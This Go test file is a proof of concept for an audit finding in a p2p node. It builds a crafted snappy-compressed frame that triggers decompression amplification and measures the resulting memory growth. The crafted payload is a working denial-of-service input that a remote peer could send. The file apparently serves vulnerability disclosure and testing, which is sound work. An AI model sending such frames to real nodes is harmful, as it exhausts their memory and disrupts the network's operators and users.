package p2p

// PoC for FINDING-02: snappy decompression amplification in p2p message handling.
// Run: GOARCH=arm64 CGO_ENABLED=0 go test ./p2p -run TestSnappyDecompressAmplification -v
// No network involved; the frame is exactly what Peer.readLoop accepts from a remote peer.

import (
	"bufio"
	"encoding/binary"
	"fmt"
	"hash/crc32"
	"os"
	"strings"
	"testing"
)

func rssMB() float64 {
	f, _ := os.Open("/proc/self/status")
	defer f.Close()
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		l := sc.Text()
		if strings.HasPrefix(l, "VmRSS:") {
			var kb float64
			fmt.Sscanf(strings.TrimSpace(strings.TrimPrefix(l, "VmRSS:")), "%f", &kb)
			return kb / 1024
		}
	}
	return 0
}

// snappy block: varint(dlen) + literal 'A' + N x copy64(from offset 1)
// 3 bytes in -> 64 bytes out (21.3x amplification for the whole frame)
func buildSnappyAmp(ncopies int) ([]byte, int) {
	outLen := 1 + ncopies*64
	p := make([]byte, 0, 16+ncopies*3)
	var tmp [10]byte
	n := binary.PutUvarint(tmp[:], uint64(outLen))
	p = append(p, tmp[:n]...)
	p = append(p, 0x00, 'A') // literal tag len=1
	for i := 0; i < ncopies; i++ {
		p = append(p, 0xfe, 0x01, 0x00) // 0b10 copy, len=64, offset=1 (2-byte LE)
	}
	return p, outLen
}

func buildFrame(payload []byte) []byte {
	buf := make([]byte, dataBegin+len(payload))
	binary.BigEndian.PutUint32(buf, 1024) // mainnet chainID
	binary.BigEndian.PutUint16(buf[messageTypeBegin:messageTypeEnd], uint16(SyncBlockResponse))
	binary.BigEndian.PutUint16(buf[versionBegin:versionEnd], 1)
	binary.BigEndian.PutUint32(buf[dataLengthBegin:dataLengthEnd], uint32(len(payload)))
	binary.BigEndian.PutUint32(buf[dataChecksumBegin:dataChecksumEnd], crc32.ChecksumIEEE(payload))
	binary.BigEndian.PutUint32(buf[reservedBegin:reservedEnd], reservedCompressionFlag)
	copy(buf[dataBegin:], payload)
	return buf
}

func TestSnappyDecompressAmplification(t *testing.T) {
	for _, copies := range []int{16384, 65536, 3330000} {
		payload, outLen := buildSnappyAmp(copies)
		frame := buildFrame(payload)
		if len(payload) > maxDataLength {
			t.Fatalf("payload %d > maxDataLength %d", len(payload), maxDataLength)
		}
		m, err := parseP2PMessage(frame)
		if err != nil {
			t.Fatal(err)
		}
		r0 := rssMB()
		data, derr := m.data() // exactly what PeerManager.HandleMessage calls at peer_manager.go:871
		r1 := rssMB()
		t.Logf("frame=%d B (limit=%d) declared=%d got=%d err=%v RSS %.1f -> %.1f MB (+%.1f MB) ratio=%.1fx",
			len(frame), maxDataLength, outLen, len(data), derr, r0, r1, r1-r0,
			float64(len(data))/float64(len(frame)))
	}
}
